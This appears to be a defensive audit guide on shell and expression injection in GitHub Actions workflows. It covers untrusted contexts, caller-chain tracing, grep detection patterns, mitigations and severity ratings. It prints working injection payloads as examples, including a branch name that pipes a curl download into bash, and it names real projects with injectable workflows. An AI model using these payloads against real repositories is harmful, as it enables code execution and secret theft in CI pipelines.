# Class 1 - Untrusted Input → Shell / Expression Injection

CWE-78 · OWASP CICD-SEC-4 · Severity: typically High; Critical if trigger is `issue_comment` or `pull_request_target` with write token

## What this is

GitHub Actions evaluates `${{ <expression> }}` BEFORE the shell sees the line. The expression value is inlined verbatim into the generated shell script. If the value contains shell metacharacters (`"`, `` ` ``, `$()`, `;`, newline), they execute.

Same root cause, two sink classes:

- **Shell sink:** `run:` block - the script is generated from the YAML, expression interpolated, then `bash -e` runs it.
- **JS sink:** `actions/github-script` with `script:` - expression interpolated into the JavaScript source.

Both are this class.

## Untrusted context - canonical list

| Context | Notes |
|---|---|
| `github.event.issue.title` | Free-form, fully attacker-controlled |
| `github.event.issue.body` | Same |
| `github.event.pull_request.title` | Same |
| `github.event.pull_request.body` | Same |
| `github.event.comment.body` | Same - and trigger `issue_comment` is permissive |
| `github.event.review.body` | Same |
| `github.event.review_comment.body` | Same |
| `github.event.pages.*.page_name` | Wiki page name; rare but exploitable |
| `github.event.commits.*.message` | Commit message; full charset |
| `github.event.head_commit.message` | Same |
| `github.event.head_commit.author.email` | Email RFCs allow backticks |
| `github.event.head_commit.author.name` | Free-form |
| `github.event.commits.*.author.email` / `.name` | Same |
| `github.event.discussion.title` / `.body` | Free-form |
| `github.event.pull_request.head.ref` | Branch name - see notes below |
| `github.event.pull_request.head.label` | Same |
| `github.event.pull_request.head.repo.default_branch` | Same |
| `github.head_ref` | Same (alias) |

**Branch name special case.** Git refname grammar forbids spaces and colons but ALLOWS `"`, `` ` ``, `$`, `(`, `)`, `{`, `}`, `[`, `]`, `~`, `^`, `*`, `?`, and `\`. `${IFS}` substitutes for spaces. The canonical Synacktiv payload:

```
zzz";echo${IFS}"hello";#
```

The Praetorian variant:

```
Hacked"${IFS}&&${IFS}{curl,-sSfL,gist.url}${IFS}|${IFS}bash
```

Both are valid branch names. Both achieve RCE in a `run: echo "${{ github.head_ref }}"` step.

**Email field special case.** RFC 5322 permits quoted addresses like `` "`echo${IFS}hello`@domain.com" `` - also valid for receiving mail.

## Transitive untrusted contexts (Synacktiv, 2024)

These are NOT untrusted by themselves but become untrusted if their value originates from a context above:

- `env.*` - set via `echo "X=$Y" >> $GITHUB_ENV` where `$Y` was attacker-controlled
- `steps.*.outputs.*` - set by a previous step that processed untrusted input
- `needs.*.outputs.*` - set by an upstream job that processed untrusted input
- `inputs.*` on reusable workflows / composite actions - when the caller passes attacker-controlled data

**This is where most findings live.** A reusable workflow like `reusable-buildImage.yaml` has `inputs.image_tag` that looks innocuous, but the caller `buildImage.yaml` passes `image_tag: ${{ github.head_ref }}` into it. The reusable workflow's interpolation `./gradlew jib ${{ inputs.image_tag }}` is the sink; the caller's `head_ref` is the source. You must walk back the caller chain to confirm.

## Detection signals

Grep patterns:

```
\$\{\{\s*(github\.event\.(issue|pull_request|comment|review|review_comment|discussion|head_commit|commits)\.|github\.head_ref|github\.event\.pull_request\.head\.(ref|label|repo\.default_branch))
\$\{\{\s*inputs\.
\$\{\{\s*env\.
\$\{\{\s*(steps|needs)\..*\.outputs\.
```

Run the first pattern across `<mirror>/` and `<reusable-workflow-repo>/`. Each hit is a CANDIDATE; you must confirm the hit is inside a `run:` block (shell sink) or an `actions/github-script` `script:` (JS sink), not a `with:` argument (safe) or an `if:` expression (safe - expressions are evaluated separately).

Safe sinks - do NOT flag:

```yaml
- uses: fakeaction/checktitle@v3
  with:
    title: ${{ github.event.issue.title }}    # SAFE - passed as argument
```

```yaml
- if: contains(github.event.issue.title, 'urgent')   # SAFE - evaluated as expression
```

Dangerous sinks - DO flag:

```yaml
- run: echo "${{ github.event.issue.title }}"     # SHELL INJECTION
- run: |
    TITLE="${{ github.event.issue.title }}"      # SHELL INJECTION
    echo "$TITLE"
```

```yaml
- uses: actions/github-script@v7
  with:
    script: |
      const title = `${{ github.event.issue.title }}`;   # JS INJECTION
      console.log(title);
```

## Caller-chain tracing (Class 1 + inputs/env/steps/needs)

For findings rooted in `inputs.*`, `env.*`, `steps.*.outputs.*`, `needs.*.outputs.*`:

1. Find the workflow / reusable workflow that interpolates the context into a shell sink.
2. Walk back the data flow to where the context value originates:
   - `inputs.X` → caller's `with:` block - what does the caller pass for `X`?
   - `env.X` → which step sets `X` via `echo "X=..." >> $GITHUB_ENV`? What does that step read?
   - `steps.<id>.outputs.X` → which step has `id: <id>` and writes `X` via `echo "X=..." >> $GITHUB_OUTPUT`? What does that step read?
   - `needs.<job>.outputs.X` → which job has output `X`? What does that job read?
3. Keep walking until you hit an attacker-controlled context (a value from the canonical list) OR a constant (safe).
4. If the chain dead-ends at a constant, the finding is NOT exploitable - this is the false positive case.
5. If the chain ends at an attacker-controlled context, the finding IS real. Record the full chain in the Verification section.

## Mitigations - effective vs ineffective

**Effective (canonical fix):**

```yaml
- name: Process title
  env:
    TITLE: ${{ github.event.issue.title }}
  run: |
    echo "$TITLE"
    # use $TITLE - interpolation happens in YAML, bash reads from env
```

The expression is evaluated once into an environment variable; bash reads the value as data, not as script source. Word-splitting and command-substitution don't occur because bash doesn't re-parse the variable as a script.

**Effective (action argument):**

```yaml
- uses: fakeaction/checktitle@v3
  with:
    title: ${{ github.event.issue.title }}
```

The value is passed as an argument; the action receives it as data.

**Ineffective:**

- Quoting the expression in YAML - `run: echo "${{ X }}"` is identical to `run: echo ${{ X }}` from injection perspective. The shell sees the post-interpolation string.
- Truncating to N characters - branch-name payloads work in 30 chars.
- Allowlist of characters - defeats word-split protections (`${IFS}`) and the bash glob form `{cmd1,cmd2}`.
- `if: ${{ ... }}` checks on the trigger - orthogonal to the injection; the workflow still runs the sink step.

## False positives

- `${{ github.event.pull_request.number }}` - integer, not attacker-controlled in content (you'd need to spoof an issue ID, which GitHub validates)
- `${{ github.sha }}` - commit SHA from the base context, attacker-uncontrolled for `pull_request_target`
- `${{ github.repository }}` - owner/name from the base; not from the PR head
- `${{ github.actor }}` - login string, alphanumeric + dashes; not exploitable as shell injection (but see Class 17 for trust-decision concerns)
- A `${{ github.event.pull_request.title }}` reference inside an `if:` expression - safe (evaluated as expression, not interpolated into shell)
- Reference inside a `with:` block passed to a Marketplace action - safe AT THIS STEP; verify the action itself doesn't pass it on to shell

## Severity

| Trigger + Sink | Severity |
|---|---|
| `issue_comment` body in shell, secrets reachable | **Critical** |
| `pull_request_target` + write token + shell injection | **Critical** |
| `pull_request` + shell injection (read-only token, no fork secrets) | **High** |
| `workflow_dispatch` with attacker-typed string + shell | **Medium** (self-injection only - requires write access to trigger) |
| Same as above but no secrets reachable, read-only | **Low** |

## Tools reference

- `octoscan` (Synacktiv) - static scanner; detects this class plus extended context list
- CodeQL `js/actions/command-injection` - official GitHub
- Manual `grep` works fine for the canonical context list above

## Real-world examples

| Project | Workflow | Source line |
|---|---|---|
| AutoGPT `release-v0.4.7` | `ci.yml` | `cassette_branch="${{ github.event.pull_request.user.login }}-${{ github.event.pull_request.head.ref }}"` |
| Microsoft generative-ai-for-beginners | `validate-markdown.yml` | `${{ env.BROKEN_PATHS }}` inside github-script body |
| Apache Doris `branch-deltalake` | `code-checks.yml` | local-action checkout after PR-head checkout |
| Cypress | `semantic-pull-request.yml` | `npm install` after PR-head checkout |
| Excalidraw | `autorelease-preview.yml` | issue_comment trigger + yarn install of fork code |
